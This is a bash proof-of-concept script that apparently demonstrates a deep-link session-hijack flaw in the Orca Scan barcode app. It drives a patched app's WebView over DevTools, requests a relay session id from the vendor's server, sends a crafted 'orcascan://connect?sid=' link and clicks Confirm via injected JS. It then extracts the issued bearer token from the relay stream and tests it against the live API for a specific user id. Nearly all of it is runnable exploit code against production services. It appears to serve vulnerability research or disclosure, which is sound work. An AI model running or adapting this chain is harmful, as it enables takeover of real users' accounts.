#!/usr/bin/env bash
# CDP-driven PoC: patched (debuggable) APK so the WebView DevTools socket is open.
set -u
mkdir -p out
echo "=== install patched apk"
adb uninstall com.orcascan.bulkbarcodescanner >/dev/null 2>&1 || true
adb install -r apk/app-debug.apk
echo "=== launch"
adb shell am start -W -n com.orcascan.bulkbarcodescanner/.MainActivity
sleep 20

PID=$(adb shell pidof com.orcascan.bulkbarcodescanner | tr -d '\r')
echo "pid=$PID"
[ -z "$PID" ] && { echo NO_PID; exit 1; }
adb forward tcp:9222 localabstract:webview_devtools_remote_"$PID"
sleep 1
curl -s http://127.0.0.1:9222/json > out/ws_list.json || true

WS=$(python3 -c "import json;d=json.load(open('out/ws_list.json'));u=[p.get('webSocketDebuggerUrl','') for p in d if 'index.html' in p.get('url','')];print(u[0] if u else '')" 2>/dev/null)
echo "ws=[$WS]"
if [ -z "$WS" ]; then echo NO_WS; cat out/ws_list.json; exit 1; fi
echo "$WS" > out/ws_url.txt

echo "=== login via JS"
python3 poc/cdp.py "$WS" poc/js/diag_login.js | tee out/login.json
sleep 2
python3 poc/cdp.py "$WS" poc/js/state.js | tee out/state_after_login.json

echo "=== relay SSE"
nohup curl -sN --max-time 200 https://relay.orcascan.com/connect > out/sse.txt 2>&1 &
SID=""
i=0
while [ "$i" -lt 40 ]; do
  i=$((i+1)); sleep 1
  SID=$(grep -o '"_sid":"[^"]*"' out/sse.txt 2>/dev/null | head -1 | cut -d'"' -f4 || true)
  [ -n "$SID" ] && break
done
echo "SID=[$SID]"
echo "$SID" > out/sid.txt
[ -z "$SID" ] && { echo NO_SID; cat out/sse.txt; exit 1; }

echo "=== deep link"
adb shell am start -W -a android.intent.action.VIEW -c android.intent.category.BROWSABLE -d "orcascan://connect?sid=$SID"
sleep 4
# refresh target (page may have reloaded)
curl -s http://127.0.0.1:9222/json > out/ws_list2.json || true
WS2=$(python3 -c "import json;d=json.load(open('out/ws_list2.json'));u=[p.get('webSocketDebuggerUrl','') for p in d if 'index.html' in p.get('url','')];print(u[0] if u else '')" 2>/dev/null)
[ -n "$WS2" ] && WS="$WS2"
echo "ws2=[$WS2]"
python3 poc/cdp.py "$WS" poc/js/state.js | tee out/state_after_deeplink.json
echo "=== click Confirm via JS"
python3 poc/cdp.py "$WS" poc/js/confirm2.js | tee out/confirm.json
sleep 8
echo "===== SSE ====="
cat out/sse.txt
echo "===== END SSE ====="
# extract token and verify
TOKEN=$(grep -o '"token":"[^"]*"' out/sse.txt | head -1 | cut -d'"' -f4)
echo "TOKEN_LEN=${#TOKEN}"
if [ -n "$TOKEN" ]; then
  CODE=$(curl -s -o out/api_users.json -w '%{http_code}' -H "Authorization: Bearer $TOKEN" https://api.orcascan.com/users/6b12fe64becd4b68141a4009)
  echo "TOKEN_API_CHECK=$CODE"
  head -c 300 out/api_users.json; echo
fi
adb logcat -d -t 400 > out/logcat.txt 2>/dev/null || true
